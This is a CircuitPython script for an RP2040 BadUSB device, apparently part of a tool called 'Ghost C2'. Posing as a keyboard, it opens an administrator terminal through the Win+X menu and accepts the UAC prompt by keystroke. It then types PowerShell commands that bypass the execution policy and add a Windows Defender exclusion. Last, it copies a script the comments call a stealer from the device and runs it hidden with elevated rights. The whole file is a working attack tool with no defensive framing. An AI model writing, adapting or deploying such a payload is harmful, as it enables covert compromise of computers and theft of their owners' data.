# Ghost C2 - BadUSB Elevated Payload (Win+X + UAC)
# Rename to code.py before deploying on RP2040

import time
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keycode import Keycode

# Tipo do alvo / Target type: "NOTEBOOK" (10 DOWNs) ou "DESKTOP" (9 DOWNs)
# O menu Win+X tem itens diferentes em cada um
# Win+X menu has different items on each
DEVICE_TYPE = "NOTEBOOK"

# Initialize
time.sleep(1)
kbd = Keyboard(usb_hid.devices)
time.sleep(0.5)

# Mapeamento ABNT2 / ABNT2 scancode mapping
ABNT2_SPECIAL = {
    "'":  (0x35, False),
    '"':  (0x35, True),
    '\\': (0x64, False),
    '|':  (0x64, True),
    '/':  (0x87, False),
    '?':  (0x87, True),
    ';':  (0x38, False),
    ':':  (0x38, True),
    '[':  (0x30, False),
    ']':  (0x31, False),
    '{':  (0x30, True),
    '}':  (0x31, True),
    '~':  (0x34, False),
    '^':  (0x34, True),
    '=':  (0x2E, False),
    '+':  (0x2E, True),
    '-':  (0x2D, False),
    '_':  (0x2D, True),
    '.':  (0x37, False),
    ',':  (0x36, False),
    '<':  (0x36, True),
    '>':  (0x37, True),
}

US_KEYS = {
    'a':Keycode.A,'b':Keycode.B,'c':Keycode.C,'d':Keycode.D,
    'e':Keycode.E,'f':Keycode.F,'g':Keycode.G,'h':Keycode.H,
    'i':Keycode.I,'j':Keycode.J,'k':Keycode.K,'l':Keycode.L,
    'm':Keycode.M,'n':Keycode.N,'o':Keycode.O,'p':Keycode.P,
    'q':Keycode.Q,'r':Keycode.R,'s':Keycode.S,'t':Keycode.T,
    'u':Keycode.U,'v':Keycode.V,'w':Keycode.W,'x':Keycode.X,
    'y':Keycode.Y,'z':Keycode.Z,
    '1':Keycode.ONE,'2':Keycode.TWO,'3':Keycode.THREE,
    '4':Keycode.FOUR,'5':Keycode.FIVE,'6':Keycode.SIX,
    '7':Keycode.SEVEN,'8':Keycode.EIGHT,'9':Keycode.NINE,
    '0':Keycode.ZERO,
    ' ':Keycode.SPACE,
}

US_SHIFT_KEYS = {
    '!': Keycode.ONE, '@': Keycode.TWO, '#': Keycode.THREE,
    '$': Keycode.FOUR, '%': Keycode.FIVE,
    '&': Keycode.SEVEN, '*': Keycode.EIGHT,
    '(': Keycode.NINE, ')': Keycode.ZERO,
}


# Funcoes de digitacao / Typing functions
def type_char(c):
    """Type a single character with ABNT2 mapping."""
    if c in ABNT2_SPECIAL:
        scancode, need_shift = ABNT2_SPECIAL[c]
        if need_shift:
            kbd.press(Keycode.SHIFT)
            time.sleep(0.01)
        report = bytearray(8)
        report[0] = 0x02 if need_shift else 0x00
        report[2] = scancode
        try:
            usb_hid.devices[0].send_report(report)
        except:
            for dev in usb_hid.devices:
                if dev.usage == 6 and dev.usage_page == 1:
                    dev.send_report(report)
                    break
        time.sleep(0.02)
        report[0] = 0x00
        report[2] = 0x00
        try:
            usb_hid.devices[0].send_report(report)
        except:
            for dev in usb_hid.devices:
                if dev.usage == 6 and dev.usage_page == 1:
                    dev.send_report(report)
                    break
        if need_shift:
            kbd.release(Keycode.SHIFT)
        time.sleep(0.02)
        if c in ('~', '^'):
            kbd.press(Keycode.SPACE)
            kbd.release(Keycode.SPACE)
            time.sleep(0.02)
        return

    if c.isupper() and c.lower() in US_KEYS:
        kbd.press(Keycode.SHIFT, US_KEYS[c.lower()])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c in US_KEYS:
        kbd.press(US_KEYS[c])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c in US_SHIFT_KEYS:
        kbd.press(Keycode.SHIFT, US_SHIFT_KEYS[c])
        kbd.release_all()
        time.sleep(0.02)
        return

    if c == '\t':
        kbd.press(Keycode.TAB)
        kbd.release_all()
        time.sleep(0.02)
        return
    if c == '\n':
        kbd.press(Keycode.ENTER)
        kbd.release_all()
        time.sleep(0.02)
        return

def type_string(s, delay=0.03):
    for c in s:
        type_char(c)
        time.sleep(delay)

def press_enter():
    kbd.press(Keycode.ENTER)
    kbd.release_all()
    time.sleep(0.1)

def press_key(*keys):
    kbd.press(*keys)
    kbd.release_all()
    time.sleep(0.15)


# Execucao do payload elevado / Elevated payload execution
DOWN_COUNT = 10 if DEVICE_TYPE == "NOTEBOOK" else 9

# Win+X -> Menu Power User
time.sleep(0.8)
press_key(Keycode.GUI, Keycode.X)
time.sleep(0.5)

# Navega ate Terminal (Admin) / Navigate to Terminal (Admin)
for _ in range(DOWN_COUNT):
    press_key(Keycode.DOWN_ARROW)
    time.sleep(0.05)

time.sleep(0.3)
press_enter()

# UAC -> Aceita / Accept
time.sleep(1.5)
press_key(Keycode.LEFT_ARROW)
time.sleep(0.3)
press_enter()

# Espera terminal elevado / Wait for elevated terminal
time.sleep(3.0)

# PowerShell com bypass
type_string("powershell -EP Bypass -NoProfile", delay=0.02)
press_enter()
time.sleep(1.5)

# Payload elevado / Elevated payload
payload_lines = [
    "Add-MpPreference -ExclusionPath $env:TEMP -ErrorAction SilentlyContinue",
    # Procura drive CIRCUITPY / Scan drives for CIRCUITPY
    "$drv = $null",
    "foreach ($d in 'D','E','F','G','H','I','J','K','L','M','N','O') {",
    "  $p = \"${d}:\\boot.py\"",
    "  if (Test-Path $p) { $drv = $d; break }",
    "}",
    # Resolve python.exe real (alias da Microsoft Store perde token de elevacao)
    "$py = $null",
    "$pp = where.exe python.exe 2>$null",
    "if ($pp) { $py = ($pp | Where-Object { $_ -notlike '*WindowsApps*' } | Select-Object -First 1) }",
    "if (-not $py -and $pp) { $py = $pp | Select-Object -First 1 }",
    "if (-not $py) { $py = 'python.exe' }",
    # Copia e executa stealer oculto / Copy and run stealer hidden
    "if ($drv) {",
    "  $src = \"${drv}:\\s.py\"",
    "  $dst = \"$env:TEMP\\svc.py\"",
    "  Copy-Item $src $dst -Force",
    # UseShellExecute=false herda token de elevacao / inherits elevation token
    "  $si = New-Object System.Diagnostics.ProcessStartInfo",
    "  $si.FileName = $py",
    "  $si.Arguments = $dst",
    "  $si.UseShellExecute = $false",
    "  $si.CreateNoWindow = $true",
    "  [System.Diagnostics.Process]::Start($si) | Out-Null",
    "}",
    # Fecha terminal visivel / Close visible terminal
    "exit",
]

for line in payload_lines:
    type_string(line, delay=0.015)
    press_enter()
    time.sleep(0.08)

# Fecha aba do Windows Terminal / Close Windows Terminal tab
time.sleep(0.5)
type_string("exit", delay=0.02)
press_enter()
time.sleep(0.5)
